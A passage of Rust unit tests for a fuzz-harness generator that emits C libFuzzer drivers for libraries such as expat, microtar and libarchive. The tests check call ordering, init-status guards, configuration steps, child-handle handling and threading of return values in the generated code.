        assert!(main.contains("cfg.tag[_bhf_i_cfg_tag] = (char)bhf_u8(&Cur)"));
        assert!(main.contains("struct config _bhf_value_out"));
        assert!(main.contains("struct config * out = &_bhf_value_out"));
        assert!(main.contains("free((void *)cfg.name)"));
        assert!(main.contains("free((void *)_bhf_value_out.name)"));

        if Command::new("clang").arg("--version").output().is_err() {
            eprintln!("skipping generated C harness compile: clang not on PATH");
            return;
        }
        let obj = work.join("main.o");
        let output = Command::new("clang")
            .arg("-std=c99")
            .arg("-I")
            .arg(&work)
            .arg("-I")
            .arg(PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("../../c_runtime"))
            .arg("-c")
            .arg(&result.main_c)
            .arg("-o")
            .arg(&obj)
            .output()
            .expect("spawn clang");
        assert!(
            output.status.success(),
            "clang failed\nstdout:\n{}\nstderr:\n{}\nmain.c:\n{}",
            String::from_utf8_lossy(&output.stdout),
            String::from_utf8_lossy(&output.stderr),
            main
        );
    }

    #[test]
    fn status_int_return_is_recognized_for_init_guard() {
        // #12: only a bare signed-int (0==success) return guards the op-loop.
        assert!(c_type_is_status_int("int"));
        assert!(c_type_is_status_int("int32_t"));
        assert!(c_type_is_status_int(" long "));
        // A pointer/handle/unsigned/void return is NOT a 0==success status.
        assert!(!c_type_is_status_int("void"));
        assert!(!c_type_is_status_int("mtar_t *"));
        assert!(!c_type_is_status_int("char *"));
        assert!(!c_type_is_status_int("unsigned"));
        assert!(!c_type_is_status_int("size_t"));
    }

    #[test]
    fn mined_protocol_keeps_stream_then_finalize_calls_and_safe_literals() {
        let (_out_guard, out) = temp_dir("seq-mined-protocol");
        let parse_step = CLifecycleStep {
            name: "XML_Parse".to_owned(),
            params: vec![
                CParameter {
                    name: "data".to_owned(),
                    c_type: "const char *".to_owned(),
                },
                CParameter {
                    name: "size".to_owned(),
                    c_type: "int".to_owned(),
                },
                CParameter {
                    name: "is_final".to_owned(),
                    c_type: "int".to_owned(),
                },
            ],
            return_type: "int".to_owned(),
            role: CStepRole::Operation,
        };
        let reset_step = CLifecycleStep {
            name: "XML_ParserReset".to_owned(),
            params: vec![CParameter {
                name: "encoding".to_owned(),
                c_type: "const char *".to_owned(),
            }],
            return_type: "int".to_owned(),
            role: CStepRole::Operation,
        };
        let args = GenerateCSequenceArgs {
            decoder_limits: Default::default(),
            harness_id: "H-PROTOCOL".to_owned(),
            output_dir: out.clone(),
            source_path: PathBuf::from("/tmp/xmlparse.c"),
            target: cfunction("XML_Parse"),
            handle_type: "XML_Parser".to_owned(),
            handle_param_type: "XML_Parser".to_owned(),
            init_returns_handle: true,
            init_out_handle_argument: None,
            init_success_nonzero: false,
            handle_field_initializers: Vec::new(),
            output_drain_protocol: None,
            init_step: Some(CLifecycleStep {
                name: "XML_ParserCreate".to_owned(),
                params: vec![CParameter {
                    name: "encoding".to_owned(),
                    c_type: "const char *".to_owned(),
                }],
                return_type: "XML_Parser".to_owned(),
                role: CStepRole::Open,
            }),
            op_steps: vec![parse_step.clone()],
            protocol_steps: vec![
                CProtocolStep {
                    step: parse_step.clone(),
                    args: vec![
                        CProtocolArg::InputData,
                        CProtocolArg::InputSize,
                        CProtocolArg::Literal("0".to_owned()),
                    ],
                    has_receiver: true,
                    marks_target: true,
                    condition: None,
                    input_condition: None,
                },
                CProtocolStep {
                    step: parse_step,
                    args: vec![
                        CProtocolArg::InputData,
                        CProtocolArg::InputSize,
                        CProtocolArg::Literal("1".to_owned()),
                    ],
                    has_receiver: true,
                    marks_target: true,
                    condition: None,
                    input_condition: None,
                },
                CProtocolStep {
                    step: CLifecycleStep {
                        name: "XML_GetErrorCode".to_owned(),
                        params: Vec::new(),
                        return_type: "enum XML_Error".to_owned(),
                        role: CStepRole::Operation,
                    },
                    args: Vec::new(),
                    has_receiver: true,
                    marks_target: false,
                    condition: Some(CProtocolCondition {
                        producer_step: 1,
                        bitmask: None,
                        comparison: CProtocolComparison::Equal,
                        value: "XML_STATUS_ERROR".to_owned(),
                    }),
                    input_condition: None,
                },
                CProtocolStep {
                    step: CLifecycleStep {
                        name: "XML_ErrorString".to_owned(),
                        params: vec![CParameter {
                            name: "code".to_owned(),
                            c_type: "enum XML_Error".to_owned(),
                        }],
                        return_type: "const char *".to_owned(),
                        role: CStepRole::Operation,
                    },
                    args: vec![CProtocolArg::PriorResult(2)],
                    has_receiver: false,
                    marks_target: false,
                    condition: Some(CProtocolCondition {
                        producer_step: 1,
                        bitmask: None,
                        comparison: CProtocolComparison::Equal,
                        value: "XML_STATUS_ERROR".to_owned(),
                    }),
                    input_condition: None,
                },
                CProtocolStep {
                    step: CLifecycleStep {
                        name: "XML_GetCurrentLineNumber".to_owned(),
                        params: Vec::new(),
                        return_type: "long".to_owned(),
                        role: CStepRole::Operation,
                    },
                    args: Vec::new(),
                    has_receiver: true,
                    marks_target: false,
                    condition: None,
                    input_condition: None,
                },
                CProtocolStep {
                    step: reset_step,
                    args: vec![CProtocolArg::Literal("NULL".to_owned())],
                    has_receiver: true,
                    marks_target: false,
                    condition: None,
                    input_condition: Some(CProtocolInputCondition {
                        source: CProtocolInputSource::Size,
                        transform: CProtocolInputTransform::Modulo(2),
                        comparison: CProtocolComparison::NotEqual,
                        value: "0".to_owned(),
                    }),
                },
            ],
            protocol_objects: vec![CProtocolObject {
                constructor: CLifecycleStep {
                    name: "XML_ParserCreateNS".to_owned(),
                    params: vec![
                        CParameter {
                            name: "encoding".to_owned(),
                            c_type: "const char *".to_owned(),
                        },
                        CParameter {
                            name: "separator".to_owned(),
                            c_type: "char".to_owned(),
                        },
                    ],
                    return_type: "XML_Parser".to_owned(),
                    role: CStepRole::Open,
                },
                args: vec![
                    CProtocolArg::Literal("NULL".to_owned()),
                    CProtocolArg::Literal("'!'".to_owned()),
                ],
                uses_primary_as_parent: false,
            }],
            receiver_configuration_names: Vec::new(),
            callback_action: None,
            end_step: Some(CLifecycleStep {
                name: "XML_ParserFree".to_owned(),
                params: Vec::new(),
                return_type: "void".to_owned(),
                role: CStepRole::Close,
            }),
            target_includes: vec!["expat.h".to_owned()],
            target_includes_dirs: Vec::new(),
            target_sources: Vec::new(),
            compile_flags: Vec::new(),
            target_declared_in_header: true,
            c_runtime_include: PathBuf::from("/tmp/c_runtime"),
            type_defs: Vec::new(),
        };

        let generated = generate_c_sequence_harness(args).unwrap();
        let main = fs::read_to_string(generated.main_c).unwrap();
        assert!(main.contains("Project-mined expert protocol"), "{main}");
        assert!(
            main.contains("_bhf_protocol0_result = XML_Parse(_bhf_handle"),
            "{main}"
        );
        assert!(
            main.contains("_bhf_protocol1_result = XML_Parse(_bhf_handle"),
            "{main}"
        );
        assert!(main.contains(", 0);"), "{main}");
        assert!(main.contains(", 1);"), "{main}");
        assert!(
            main.contains("XML_GetCurrentLineNumber(_bhf_handle)"),
            "{main}"
        );
        assert!(
            main.contains("XML_ErrorString(_bhf_protocol2_result)"),
            "{main}"
        );
        assert!(
            main.contains("if (_bhf_protocol1_result == XML_STATUS_ERROR)"),
            "{main}"
        );
        assert!(
            main.contains("XML_ParserReset(_bhf_handle, NULL)"),
            "{main}"
        );
        assert!(
            main.contains("if (((uint64_t)Cur.size % 2u) != 0)"),
            "input-dependent expert guard must survive emission: {main}"
        );
        assert!(
            main.contains("XML_Parser _bhf_protocol_object0 = XML_ParserCreateNS(NULL, '!')"),
            "{main}"
        );
        assert!(
            main.contains("XML_Parse(_bhf_protocol_object0"),
            "the mined namespace object must run the same parse protocol: {main}"
        );
        assert!(
            main.contains("_bhf_protocol_lane == 1")
                && main.contains("bhf_cursor Cur = bhf_open_data(Data, Size, 42)"),
            "additional topologies must become ranked, control-separated lanes: {main}"
        );
        let portfolio = fs::read_to_string(out.join(PROTOCOL_PORTFOLIO_FILE)).unwrap();
        assert!(portfolio.contains("ranked_specialized_protocol_lanes"));
        assert!(portfolio.contains("XML_ParserCreateNS"));
        assert!(
            main.contains("XML_ParserFree(_bhf_protocol_object0)"),
            "the additional object must be released: {main}"
        );
        assert!(
            main.contains("switch ((int)bhf_ctrl_op"),
            "a reset-terminated expert prefix should compose with random exploration: {main}"
        );
    }

    #[test]
    fn sequence_harness_guards_oploop_and_teardown_on_init_status() {
        // Campaign #12: microtar's `int mtar_open(mtar_t*, const char*, const char*)`
        // returns a status; on a failed open (fuzzed nonexistent path) the handle's
        // stream is NULL, so an unconditional op-loop + teardown fclose(NULL)s ->
        // SEGV, and a self-closed handle double-frees. The op-loop AND the end-step
        // teardown must run only when the constructor succeeded (status == 0).
        let (_out_guard, out) = temp_dir("seq-guard");
        let header_source = r#"
            typedef struct mtar_t { void *stream; int pos; } mtar_t;
            int mtar_open(mtar_t *tar, const char *filename, const char *mode);
            int mtar_read(mtar_t *tar, unsigned size);
            int mtar_close(mtar_t *tar);
        "#;
        let defs = c_parser::parse_c_type_defs(header_source).unwrap();
        let args = GenerateCSequenceArgs {
            decoder_limits: Default::default(),
            harness_id: "H-MTAR".to_owned(),
            output_dir: out.clone(),
            source_path: PathBuf::from("/tmp/microtar.c"),
            target: cfunction("mtar_read"),
            handle_type: "mtar_t".to_owned(),
            handle_param_type: "mtar_t *".to_owned(),
            init_returns_handle: false,
            init_out_handle_argument: None,
            init_success_nonzero: false,
            handle_field_initializers: Vec::new(),
            output_drain_protocol: None,
            init_step: Some(CLifecycleStep {
                name: "mtar_open".to_owned(),
                params: vec![
                    CParameter {
                        name: "filename".to_owned(),
                        c_type: "const char *".to_owned(),
                    },
                    CParameter {
                        name: "mode".to_owned(),
                        c_type: "const char *".to_owned(),
                    },
                ],
                return_type: "int".to_owned(),
                role: CStepRole::Operation,
            }),
            op_steps: vec![CLifecycleStep {
                name: "mtar_read".to_owned(),
                params: vec![CParameter {
                    name: "size".to_owned(),
                    c_type: "unsigned".to_owned(),
                }],
                return_type: "int".to_owned(),
                role: CStepRole::Operation,
            }],
            protocol_steps: Vec::new(),
            protocol_objects: Vec::new(),
            receiver_configuration_names: Vec::new(),
            callback_action: None,
            end_step: Some(CLifecycleStep {
                name: "mtar_close".to_owned(),
                params: Vec::new(),
                return_type: "int".to_owned(),
                role: CStepRole::Operation,
            }),
            target_includes: vec!["microtar.h".to_owned()],
            target_includes_dirs: vec![PathBuf::from("/tmp")],
            target_sources: vec![PathBuf::from("/tmp/microtar.c")],
            compile_flags: Vec::new(),
            target_declared_in_header: true,
            c_runtime_include: PathBuf::from("/tmp/c_runtime"),
            type_defs: vec![defs],
        };
        let result = generate_c_sequence_harness(args).unwrap();
        let main = fs::read_to_string(&result.main_c).unwrap();
        let run_one_decl = main
            .find("int bhf_run_one(const uint8_t *Data, size_t Size);")
            .expect("sequence driver needs a prototype under -Wmissing-prototypes");
        let run_one_def = main
            .find("int bhf_run_one(const uint8_t *Data, size_t Size) {")
            .expect("sequence driver definition");
        let libfuzzer_decl = main
            .find("int LLVMFuzzerTestOneInput(const uint8_t *Data, size_t Size);")
            .expect("libFuzzer entry needs a prototype under -Wmissing-prototypes");
        assert!(run_one_decl < run_one_def && libfuzzer_decl < run_one_def);
        let guard = main
            .find("if (_bhf_init_result == 0) {")
            .expect("op-loop must be guarded on constructor success");
        let loop_pos = main.find("_bhf_lifecycle_count").unwrap();
        let close_pos = main.find("mtar_close(&_bhf_handle)").unwrap();
        assert!(
            guard < loop_pos,
            "op-loop must be inside the success guard: {main}"
        );
        assert!(
            guard < close_pos,
            "teardown must be inside the success guard: {main}"
        );
        // A plain signed integer returned by an ordinary operation is often
        // positive progress, not a 0==success status (`read`, parser enums).
        // Do not terminate the sequence merely because it is nonzero.
        assert!(
            !main.contains("if (_bhf_step0_result != 0) {"),
            "an ordinary integer result must not be treated as a status: {main}"
        );
        let _ = fs::remove_dir_all(&out);
    }

    #[test]
    fn configuration_runs_between_construction_and_use() {
        // libarchive's own tests call `archive_read_support_format_all`
        // immediately after `archive_read_new` — without it the reader supports
        // NOTHING and every input dies at the first header. A fuzzed op program
        // performs that step only by luck, so most executions never reach the
        // code the target exists to run. Measured on expat, installing handlers
        // was worth +323 library lines.
        let (_out_guard, out) = temp_dir("seq-config");
        let header_source = r#"
            typedef struct arc { int fmt; } arc;
            typedef void (*arc_handler)(void *opaque);
            int arc_new(arc *a);
            int arc_support_format_all(arc *a);
            void arc_set_handler(arc *a, arc_handler handler);
            void arc_set_user_data(arc *a, void *opaque);
            int arc_stop(arc *a, int resumable);
            int arc_next_header(arc *a, unsigned n);
            int arc_free(arc *a);
        "#;
        let defs = c_parser::parse_c_type_defs(header_source).unwrap();
        let args = GenerateCSequenceArgs {
            decoder_limits: Default::default(),
            harness_id: "H-ARCCFG".to_owned(),
            output_dir: out.clone(),
            source_path: PathBuf::from("/tmp/arc.c"),
            target: cfunction("arc_next_header"),
            handle_type: "arc".to_owned(),
            handle_param_type: "arc *".to_owned(),
            init_returns_handle: false,
            init_out_handle_argument: None,
            init_success_nonzero: false,
            handle_field_initializers: vec![
                CHandleFieldInitializer {
                    field: "fmt".to_owned(),
                    value: "7".to_owned(),
                },
                CHandleFieldInitializer {
                    field: "not_declared".to_owned(),
                    value: "9".to_owned(),
                },
            ],
            output_drain_protocol: None,
            init_step: Some(CLifecycleStep {
                name: "arc_new".to_owned(),
                params: Vec::new(),
                return_type: "int".to_owned(),
                role: CStepRole::Open,
            }),
            op_steps: vec![
                CLifecycleStep {
                    name: "arc_next_header".to_owned(),
                    params: vec![CParameter {
                        name: "n".to_owned(),
                        c_type: "unsigned".to_owned(),
                    }],
                    return_type: "int".to_owned(),
                    role: CStepRole::Operation,
                },
                CLifecycleStep {
                    name: "arc_support_format_all".to_owned(),
                    params: Vec::new(),
                    return_type: "int".to_owned(),
                    role: CStepRole::Configure,
                },
                CLifecycleStep {
                    name: "arc_set_handler".to_owned(),
                    params: vec![CParameter {
                        name: "handler".to_owned(),
                        c_type: "arc_handler".to_owned(),
                    }],
                    return_type: "void".to_owned(),
                    role: CStepRole::Configure,
                },
                CLifecycleStep {
                    name: "arc_set_user_data".to_owned(),
                    params: vec![CParameter {
                        name: "opaque".to_owned(),
                        c_type: "void *".to_owned(),
                    }],
                    return_type: "void".to_owned(),
                    role: CStepRole::Configure,
                },
            ],
            protocol_steps: Vec::new(),
            protocol_objects: Vec::new(),
            receiver_configuration_names: vec!["arc_set_user_data".to_owned()],
            callback_action: Some(CCallbackAction {
                step: CLifecycleStep {
                    name: "arc_stop".to_owned(),
                    params: vec![CParameter {
                        name: "resumable".to_owned(),
                        c_type: "int".to_owned(),
                    }],
                    return_type: "int".to_owned(),
                    role: CStepRole::Operation,
                },
                alternative_steps: Vec::new(),
                configuration_name: "arc_set_handler".to_owned(),
                configuration_arg: 0,
            }),
            end_step: Some(CLifecycleStep {
                name: "arc_free".to_owned(),
                params: Vec::new(),
                return_type: "int".to_owned(),
                role: CStepRole::Close,
            }),
            target_includes: vec!["arc.h".to_owned()],
            target_includes_dirs: vec![PathBuf::from("/tmp")],
            target_sources: vec![PathBuf::from("/tmp/arc.c")],
            compile_flags: Vec::new(),
            target_declared_in_header: true,
            c_runtime_include: PathBuf::from("/tmp/c_runtime"),
            type_defs: vec![defs],
        };
        let main = fs::read_to_string(&generate_c_sequence_harness(args).unwrap().main_c).unwrap();

        let initialized = main
            .find("_bhf_handle.fmt = 7;")
            .expect("maintained public-field precondition must be emitted");
        assert!(initialized < main.find("arc_new(&_bhf_handle)").unwrap());
        assert!(!main.contains("_bhf_handle.not_declared"));

        // Configuration is unconditional, and sits after construction but before
        // the op loop.
        let configured = main
            .find("arc_support_format_all(&_bhf_handle)")
            .expect("configuration must be emitted");
        let constructed = main.find("arc_new(&_bhf_handle)").expect("constructor");
        let loop_start = main.find("_bhf_lifecycle_count").expect("op loop");
        assert!(
            constructed < configured && configured < loop_start,
            "configuration must run between construction and the op loop:\n{main}"
        );
        // It is deliberately not repeated as a fuzz-selected op: pointer-valued
        // setters borrow stable storage through teardown, while a case-local
        // allocation would become dangling as soon as that switch arm exits.
        assert!(
            main.matches("arc_support_format_all(").count() == 1,
            "configuration must run exactly once from stable setup storage:\n{main}"
        );
        assert!(
            main.contains("static void _bhf__bhf_cfg1_handler_trampoline(void *opaque)"),
            "unconditional callback configuration needs its own trampoline support:\n{main}"
        );
        assert!(
            main.contains("arc_set_user_data(&_bhf_handle, &_bhf_handle)"),
            "an expert receiver-as-user-data recipe must retain the live handle:\n{main}"
        );
        assert!(
            !main.contains("free(_bhf_cfg2_opaque)"),
            "receiver-bound user data is owned by the lifecycle, not decoder storage:\n{main}"
        );
        assert!(
            main.contains("BHF_CALLBACK_OBSERVE(opaque)")
                && main.contains("(void)arc_stop((arc *)context"),
            "a registered callback action must be bounded and input-controlled:\n{main}"
        );
        let _ = fs::remove_dir_all(&out);
    }

    #[test]
    fn libarchive_memory_reader_uses_the_expert_nested_drain_protocol() {
        let (_out_guard, out) = temp_dir("seq-libarchive-pump");
        let header_source = r#"
            struct archive;
            struct archive_entry;
            typedef long la_ssize_t;
            struct archive *archive_read_new(void);
            int archive_read_support_filter_all(struct archive *);
            int archive_read_support_format_all(struct archive *);
            int archive_read_set_format(struct archive *, int);
            int archive_read_open_memory(struct archive *, const void *, size_t);
            int archive_read_next_header(struct archive *, struct archive_entry **);
            la_ssize_t archive_read_data(struct archive *, void *, size_t);
            int archive_read_data_skip(struct archive *);
            int archive_read_free(struct archive *);
        "#;
        let defs = c_parser::parse_c_type_defs(header_source).unwrap();
        let args = GenerateCSequenceArgs {
            decoder_limits: Default::default(),
            harness_id: "H-LIBARCHIVE".to_owned(),
            output_dir: out.clone(),
            source_path: PathBuf::from("/tmp/archive_read.c"),
            target: cfunction("archive_read_open_memory"),
            handle_type: "struct archive *".to_owned(),
            handle_param_type: "struct archive *".to_owned(),
            init_returns_handle: true,
            init_out_handle_argument: None,
            init_success_nonzero: false,
            handle_field_initializers: Vec::new(),
            output_drain_protocol: None,
            init_step: Some(CLifecycleStep {
                name: "archive_read_new".to_owned(),
                params: Vec::new(),
                return_type: "struct archive *".to_owned(),
                role: CStepRole::Open,
            }),
            op_steps: vec![
                CLifecycleStep {
                    name: "archive_read_open_memory".to_owned(),
                    params: vec![
                        CParameter {
                            name: "arg1".to_owned(),
                            c_type: "const void *".to_owned(),
                        },
                        CParameter {
                            name: "arg2".to_owned(),
                            c_type: "size_t".to_owned(),
                        },
                    ],
                    return_type: "int".to_owned(),
                    role: CStepRole::Operation,
                },
                CLifecycleStep {
                    name: "archive_read_next_header".to_owned(),
                    params: vec![CParameter {
                        name: "arg1".to_owned(),
                        c_type: "struct archive_entry **".to_owned(),
                    }],
                    return_type: "int".to_owned(),
                    role: CStepRole::Operation,
                },
                CLifecycleStep {
                    name: "archive_read_data".to_owned(),
                    params: vec![
                        CParameter {
                            name: "arg1".to_owned(),
                            c_type: "void *".to_owned(),
                        },
                        CParameter {
                            name: "arg2".to_owned(),
                            c_type: "size_t".to_owned(),
                        },
                    ],
                    return_type: "la_ssize_t".to_owned(),
                    role: CStepRole::Operation,
                },
                CLifecycleStep {
                    name: "archive_read_data_skip".to_owned(),
                    params: Vec::new(),
                    return_type: "int".to_owned(),
                    role: CStepRole::Operation,
                },
                CLifecycleStep {
                    name: "archive_read_support_filter_all".to_owned(),
                    params: Vec::new(),
                    return_type: "int".to_owned(),
                    role: CStepRole::Configure,
                },
                CLifecycleStep {
                    name: "archive_read_support_format_all".to_owned(),
                    params: Vec::new(),
                    return_type: "int".to_owned(),
                    role: CStepRole::Configure,
                },
                CLifecycleStep {
                    name: "archive_read_set_format".to_owned(),
                    params: vec![CParameter {
                        name: "format".to_owned(),
                        c_type: "int".to_owned(),
                    }],
                    return_type: "int".to_owned(),
                    role: CStepRole::Configure,
                },
            ],
            protocol_steps: Vec::new(),
            protocol_objects: Vec::new(),
            receiver_configuration_names: Vec::new(),
            callback_action: None,
            end_step: Some(CLifecycleStep {
                name: "archive_read_free".to_owned(),
                params: Vec::new(),
                return_type: "int".to_owned(),
                role: CStepRole::Close,
            }),
            target_includes: vec!["archive.h".to_owned()],
            target_includes_dirs: vec![PathBuf::from("/tmp")],
            target_sources: vec![PathBuf::from("/tmp/archive_read.c")],
            compile_flags: Vec::new(),
            target_declared_in_header: true,
            c_runtime_include: PathBuf::from("/tmp/c_runtime"),
            type_defs: vec![defs],
        };
        let mut wide_args = args.clone();
        let generated = generate_c_sequence_harness(args).unwrap();
        let main = fs::read_to_string(&generated.main_c).unwrap();
        let layout = fs::read_to_string(out.join(SEQUENCE_LAYOUT_FILE)).unwrap();
        let portfolio = fs::read_to_string(out.join(PROTOCOL_PORTFOLIO_FILE)).unwrap();

        let configured = main.find("archive_read_support_format_all").unwrap();
        let opened = main.find("archive_read_open_memory(_bhf_handle").unwrap();
        let header = main.find("archive_read_next_header(_bhf_handle").unwrap();
        let data = main.find("archive_read_data(_bhf_handle").unwrap();
        let freed = main.rfind("archive_read_free(_bhf_handle").unwrap();
        assert!(configured < opened && opened < header && header < data && data < freed);
        assert!(
            !main.contains("archive_read_set_format("),
            "the expert all-format setup must not be undone by an unconstrained format selector:\n{main}"
        );
        assert!(main.contains("_bhf_entry_index < 256"), "{main}");
        assert!(main.contains("_bhf_data_index < 4096"), "{main}");
        assert!(main.contains("== ARCHIVE_RETRY"), "{main}");
        assert!(main.contains("== ARCHIVE_FATAL"), "{main}");
        assert!(
            main.contains("_bhf_stream_lane")
                && main.contains("archive_read_data_skip(_bhf_handle)"),
            "the reader portfolio must preserve both valid skip and drain semantics:\n{main}"
        );
        assert!(layout.contains("\"portfolio_lanes\": 2"), "{layout}");
        assert!(
            portfolio.contains("stream_drain") && portfolio.contains("stream_skip"),
            "{portfolio}"
        );
        assert!(
            main.contains("const void * _bhf_step0_arg1 = (const void *)Data")
                && main.contains("size_t _bhf_step0_arg2 = (size_t)Size"),
            "the unnamed memory-image pointer and length must describe the same fuzz span:\n{main}"
        );
        assert!(
            !main.contains("_bhf_lifecycle_count"),
            "the proven reader protocol must replace random call ordering:\n{main}"
        );
        assert!(
            main.contains("unsigned char _bhf_archive_data_buffer[4096]")
                && main.contains(
                    "archive_read_data(_bhf_handle, _bhf_archive_data_buffer, sizeof(_bhf_archive_data_buffer))"
                )
                && !main.contains("malloc(_bhf_cap__bhf_step2_arg1"),
            "the expert drain should reuse one fixed scratch buffer instead of allocating per read:\n{main}"
        );

        wide_args.harness_id = "H-LIBARCHIVE-WIDE".to_owned();
        wide_args.target = cfunction("archive_read_open_filenames_w");
        wide_args.op_steps[0].name = "archive_read_open_filenames_w".to_owned();
        wide_args.op_steps[0].params = vec![
            CParameter {
                name: "wfilenames".to_owned(),
                c_type: "const wchar_t **".to_owned(),
            },
            CParameter {
                name: "block_size".to_owned(),
                c_type: "size_t".to_owned(),
            },
        ];
        let wide =
            fs::read_to_string(&generate_c_sequence_harness(wide_args).unwrap().main_c).unwrap();
        assert!(wide.contains("archive_read_support_filter_all(_bhf_handle)"));
        assert!(wide.contains("archive_read_support_format_all(_bhf_handle)"));
        assert!(wide.contains("const wchar_t *_bhf_paths__bhf_step0_wfilenames[2]"));
        assert!(wide.contains("archive_read_open_filenames_w(_bhf_handle"));
        assert!(wide.contains("archive_read_next_header(_bhf_handle"));
        assert!(wide.contains("archive_read_data(_bhf_handle"));
        assert!(
            !wide.contains("_bhf_lifecycle_count"),
            "every exact libarchive reader variant must use the proven drain protocol:\n{wide}"
        );
        let _ = fs::remove_dir_all(&out);
    }

    #[test]
    fn an_op_returning_a_child_handle_lets_later_ops_drive_the_child() {
        // libexpat's `XML_ExternalEntityParserCreate(parentParser, ...)` builds a
        // child parser from a STILL-LIVE parent, and the DTD/entity subsystem is
        // reachable only through that child. In the ablation this was worth +594
        // library lines on expat — more than any other single technique — and
        // without it the harness only ever drives the object it constructed.
        let (_out_guard, out) = temp_dir("seq-derived");
        let header_source = r#"
            typedef struct parser { int depth; } parser;
            int parser_init(parser *p);
            int parser_feed(parser *p, unsigned byte);
            parser *parser_child(parser *p, unsigned kind);
            int parser_free(parser *p);
        "#;
        let defs = c_parser::parse_c_type_defs(header_source).unwrap();
        let arg = |name: &str| CParameter {
            name: name.to_owned(),
            c_type: "unsigned".to_owned(),
        };
        let args = GenerateCSequenceArgs {
            decoder_limits: Default::default(),
            harness_id: "H-PARSER".to_owned(),
            output_dir: out.clone(),
            source_path: PathBuf::from("/tmp/parser.c"),
            target: cfunction("parser_feed"),
            handle_type: "parser".to_owned(),
            handle_param_type: "parser *".to_owned(),
            init_returns_handle: false,
            init_out_handle_argument: None,
            init_success_nonzero: false,
            handle_field_initializers: Vec::new(),
            output_drain_protocol: None,
            init_step: Some(CLifecycleStep {
                name: "parser_init".to_owned(),
                params: Vec::new(),
                return_type: "int".to_owned(),
                role: CStepRole::Open,
            }),
            op_steps: vec![
                CLifecycleStep {
                    name: "parser_feed".to_owned(),
                    params: vec![arg("byte")],
                    return_type: "int".to_owned(),
                    role: CStepRole::Operation,
                },
                CLifecycleStep {
                    name: "parser_child".to_owned(),
                    params: vec![arg("kind")],
                    return_type: "parser *".to_owned(),
                    // Real APIs commonly call this Create/New; it must still be
                    // treated as a derived producer while the parent is live.
                    role: CStepRole::Open,
                },
            ],
            protocol_steps: Vec::new(),
            protocol_objects: Vec::new(),
            receiver_configuration_names: Vec::new(),
            callback_action: None,
            end_step: Some(CLifecycleStep {
                name: "parser_free".to_owned(),
                params: Vec::new(),
                return_type: "int".to_owned(),
                role: CStepRole::Close,
            }),
            target_includes: vec!["parser.h".to_owned()],
            target_includes_dirs: vec![PathBuf::from("/tmp")],
            target_sources: vec![PathBuf::from("/tmp/parser.c")],
            compile_flags: Vec::new(),
            target_declared_in_header: true,
            c_runtime_include: PathBuf::from("/tmp/c_runtime"),
            type_defs: vec![defs],
        };
        let main = fs::read_to_string(&generate_c_sequence_harness(args).unwrap().main_c).unwrap();

        assert!(
            main.contains("parser * _bhf_derived = 0;")
                && main.contains("int _bhf_derived_live = 0;"),
            "a derived slot must exist:\n{main}"
        );
        // The producer stores the child — but only a non-NULL one, since the
        // API is entitled to decline and driving NULL would be our own bug.
        assert!(
            main.contains("_bhf_derived = _bhf_step1_result;")
                && main.contains("_bhf_derived_live = 1;"),
            "the child must be captured:\n{main}"
        );
        assert!(
            main.contains("if (_bhf_step1_result) {"),
            "a NULL child must not be captured:\n{main}"
        );
        assert!(
            !main.contains("if (_bhf_handle_live) { break; }"),
            "a derived producer must run on a live parent, not be gated as a primary reopen:\n{main}"
        );
        // ...and later ops can be driven against it instead of the parent.
        assert!(
            main.contains("? _bhf_derived : &_bhf_handle"),
            "ops must be able to run on the child:\n{main}"
        );
        assert!(
            main.contains("parser_feed(((_bhf_derived_live"),
            "the target op itself must reach the child:\n{main}"
        );
        let _ = fs::remove_dir_all(&out);
    }

    #[test]
    fn an_ops_return_value_can_become_a_later_ops_argument() {
        // `id = add(x); remove(id); get(id)` — use-after-remove and off-by-one
        // index bugs need the sequence to CONSUME a value it produced. With every
        // argument decoded fresh from the input, that whole class is unreachable
        // by construction.
        let (_out_guard, out) = temp_dir("seq-thread");
        let header_source = r#"
            typedef struct pool { int n; } pool;
            typedef unsigned long pool_id;
            int pool_init(pool *p);
            pool_id pool_add(pool *p, unsigned value);
            int pool_remove(pool *p, pool_id id);
            int pool_free(pool *p);
        "#;
        let defs = c_parser::parse_c_type_defs(header_source).unwrap();
        let args = GenerateCSequenceArgs {
            decoder_limits: Default::default(),
            harness_id: "H-POOL".to_owned(),
            output_dir: out.clone(),
            source_path: PathBuf::from("/tmp/pool.c"),
            target: cfunction("pool_add"),
            handle_type: "pool".to_owned(),
            handle_param_type: "pool *".to_owned(),
            init_returns_handle: false,
            init_out_handle_argument: None,
            init_success_nonzero: false,
            handle_field_initializers: Vec::new(),
            output_drain_protocol: None,
            init_step: Some(CLifecycleStep {
                name: "pool_init".to_owned(),
                params: Vec::new(),
                return_type: "int".to_owned(),
                role: CStepRole::Open,
            }),
            op_steps: vec![
                // Returns an ID, not a 0==success status. A bare `int` return is
                // treated as a status code and deliberately NOT threaded — the
                // loop already gates on it, and feeding a success code back in
                // as an argument would be noise.
                CLifecycleStep {
                    name: "pool_add".to_owned(),
                    params: vec![CParameter {
                        name: "value".to_owned(),
                        c_type: "unsigned".to_owned(),
                    }],
                    return_type: "pool_id".to_owned(),
                    role: CStepRole::Operation,
                },
                CLifecycleStep {
                    name: "pool_remove".to_owned(),
                    params: vec![CParameter {
                        name: "id".to_owned(),
                        c_type: "pool_id".to_owned(),
                    }],
                    return_type: "int".to_owned(),
                    role: CStepRole::Operation,
                },
            ],
            protocol_steps: Vec::new(),
            protocol_objects: Vec::new(),
            receiver_configuration_names: Vec::new(),
            callback_action: None,
            end_step: Some(CLifecycleStep {
                name: "pool_free".to_owned(),
                params: Vec::new(),
                return_type: "int".to_owned(),
                role: CStepRole::Close,
            }),
            target_includes: vec!["pool.h".to_owned()],
            target_includes_dirs: vec![PathBuf::from("/tmp")],
            target_sources: vec![PathBuf::from("/tmp/pool.c")],
            compile_flags: Vec::new(),
            target_declared_in_header: true,
            c_runtime_include: PathBuf::from("/tmp/c_runtime"),
            type_defs: vec![defs],
        };
        let main = fs::read_to_string(&generate_c_sequence_harness(args).unwrap().main_c).unwrap();

        // A slot exists for the produced type, and the producer stores into it.
        assert!(
            main.contains("pool_id _bhf_slot_pool_id;"),
            "slot declared:\n{main}"
        );
        assert!(
            main.contains("_bhf_slot_pool_id = _bhf_step0_result;")
                && main.contains("_bhf_slot_pool_id_live = 1;"),
            "the producer must store its result:\n{main}"
        );
        // The consumer can take the slot instead of a freshly decoded value...
        assert!(
            main.contains("_bhf_slot_pool_id_live && ") && main.contains("? _bhf_slot_pool_id :"),
            "the consumer must be able to take the threaded value:\n{main}"
        );
        // ...but never before something has stored one, and the fresh decode is
        // still there as the alternative.
